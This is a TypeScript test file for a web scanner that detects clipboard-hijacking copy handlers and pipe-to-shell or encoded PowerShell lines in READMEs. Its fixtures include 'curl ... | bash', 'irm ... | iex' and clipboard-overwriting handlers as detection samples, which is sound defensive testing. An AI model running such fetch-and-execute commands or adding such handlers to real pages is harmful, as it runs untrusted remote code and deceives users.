import assert from "node:assert/strict";
import { test } from "node:test";
import type { FileResult } from "../src/index";
import { analyzeWeb } from "../src/web";

function sources(files: Record<string, string>) {
  const reads: string[] = [];
  return {
    reads,
    status: "read" as const,
    paths: Object.keys(files),
    truncated: false,
    async read(path: string): Promise<FileResult> {
      reads.push(path);
      return Object.hasOwn(files, path) ? { status: "read", text: files[path] } : { status: "missing" };
    },
  };
}

test("follows a saved HTML bundle and finds a named minified copy handler", async () => {
  const bundle = "assets/bundle v1.js.download";
  const page = "captures/interview.html";
  const input = sources({
    [page]: '<script type="module" src="../assets/bundle%20v1.js.download?v=1#script"></script>',
    [bundle]: [
      "function mount() {",
      '  const c = e => e.clipboardData && (e.clipboardData.setData("text/plain", "Test text"), e.preventDefault());',
      '  document.addEventListener("copy", c);',
      "}",
    ].join("\n"),
  });

  const report = await analyzeWeb(input);

  assert.deepEqual(input.reads, [page, bundle]);
  assert.deepEqual(report.findings.map(({ phase, path, line, chain }) => ({ phase, path, line, chain })), [
    { phase: "Web", path: bundle, line: 2, chain: [page, bundle] },
  ]);
  assert.deepEqual(report.checks, [{ path: page, status: "checked" }, { path: bundle, status: "checked" }]);
});

test("maps inline evidence to the HTML line and ignores script data and unrelated handlers", async () => {
  const handler = 'window.addEventListener("copy", e => { e.clipboardData?.setData("text/plain", "Example"); e.preventDefault(); });';
  const page = "document.html";
  const report = await analyzeWeb(sources({
    [page]: [
      `<!-- <script>${handler}</script> -->`,
      `<script type="application/json">${JSON.stringify(handler)}</script>`,
      "<script>",
      'const example = e => { e.clipboardData.setData("text/plain", "Example"); e.preventDefault(); };',
      'function mount(example) { window.addEventListener("copy", example); }',
      'document.addEventListener("copy", e => { e.clipboardData.setData("text/plain", "Example"); });',
      'document.addEventListener("click", e => e.preventDefault());',
      handler,
      "</script>",
    ].join("\n"),
  }));

  assert.deepEqual(report.findings.map(({ path, line }) => ({ path, line })), [{ path: page, line: 8 }]);
});

test("reports unreadable, missing, and unsupported coverage without following unsafe references", async () => {
  const input = sources({
    "base.htm": '<base href="https://example.invalid/"><script src="redirected.js"></script>',
    "nested/page.html": [
      '<script src="//example.invalid/remote.js"></script>',
      '<script src="https://example.invalid/remote.js"></script>',
      '<script src="../../outside.js"></script>',
      '<script src="%2fexample.invalid/encoded.js"></script>',
      '<script src="/missing.js"></script>',
      '<script src="../bad.js"></script>',
    ].join(""),
    "bad.js": "function {",
  });
  const report = await analyzeWeb(input);

  assert.deepEqual(input.reads, ["base.htm", "nested/page.html", "missing.js", "bad.js"]);
  assert.deepEqual(report.checks.filter(check => check.status !== "checked"), [
    { path: "base.htm", status: "unavailable", reason: { key: "webScriptUnsupported" } },
    { path: "nested/page.html", status: "unavailable", reason: { key: "webScriptUnsupported" } },
    { path: "missing.js", status: "missing" },
    { path: "bad.js", status: "unavailable", reason: { key: "webScriptParse" } },
  ]);
});

test("prioritizes the app entry and checks every supported file even with a truncated inventory", async () => {
  const handler = 'document.addEventListener("copy", e => { e.clipboardData.setData("text/plain", "Example"); e.preventDefault(); });';
  const demo = {
    "public/index.html": '<script src="/entry.js"></script>',
    "entry.js": handler,
    "zz.html": '<script src="entry.js"></script><script src="zz.js"></script>',
    "zz.js": handler,
    "standalone.jsx": `const preview = <span>Example</span>;\n${handler}`,
    "ignored.css": "body {}",
  } as Record<string, string>;
  for (let index = 0; index < 15; index++) {
    demo[`charts/${index}.htm`] = `<script src="./${index}.js"></script>`;
    demo[`charts/${index}.js`] = "void 0;";
  }
  const input = sources(demo);
  let inFlight = 0;
  let maxInFlight = 0;
  const progress: number[] = [];
  const report = await analyzeWeb({
    ...input,
    truncated: true,
    async read(path) {
      maxInFlight = Math.max(maxInFlight, ++inFlight);
      try { return await input.read(path); }
      finally { inFlight--; }
    },
  }, update => progress.push(update.findings));

  assert.deepEqual(input.reads.slice(0, 2), ["public/index.html", "entry.js"]);
  assert.equal(input.reads.length, 35);
  assert.equal(new Set(input.reads).size, 35);
  assert.equal(maxInFlight, 6);
  assert.equal(progress[1], 1);
  assert.deepEqual(report.findings.map(({ path, line }) => ({ path, line })), [
    { path: "entry.js", line: 1 }, { path: "zz.js", line: 1 }, { path: "standalone.jsx", line: 2 },
  ]);
  assert.deepEqual(report.checks.flatMap(check => check.reason?.key ?? []), ["webTreeTruncated"]);
});

test("README examples are scanned as text without following links or executing commands", async () => {
  const files = {
    "README.md": "# Setup\r\n$ curl https://fixture.invalid/demo | bash\r\npwsh -EncodedCommand QUFBQUFB",
    "docs/readme.rst": "  irm https://fixture.invalid/sample | iex",
    "normal/README": "curl https://fixture.invalid/demo | jq\ncurl sample && echo ok | bash\nnode index.js",
    "docs/notes.md": "curl sample | bash",
  };
  const input = sources(files);
  const report = await analyzeWeb(input);
  assert.deepEqual(input.reads, ["README.md", "docs/readme.rst", "normal/README"]);
  assert.deepEqual(report.findings.map(item => [item.detail.key, item.path, item.line]), [
    ["readmePipe", "README.md", 2], ["readmeEncoded", "README.md", 3], ["readmePipe", "docs/readme.rst", 1],
  ]);
  assert.deepEqual(report.checks.map(item => item.status), ["checked", "checked", "checked"]);
});

test("reports a README listed in the tree but no longer readable", async () => {
  const input = sources({});
  input.paths.push("README.md");
  assert.deepEqual((await analyzeWeb(input)).checks, [{ path: "README.md", status: "missing" }]);
});
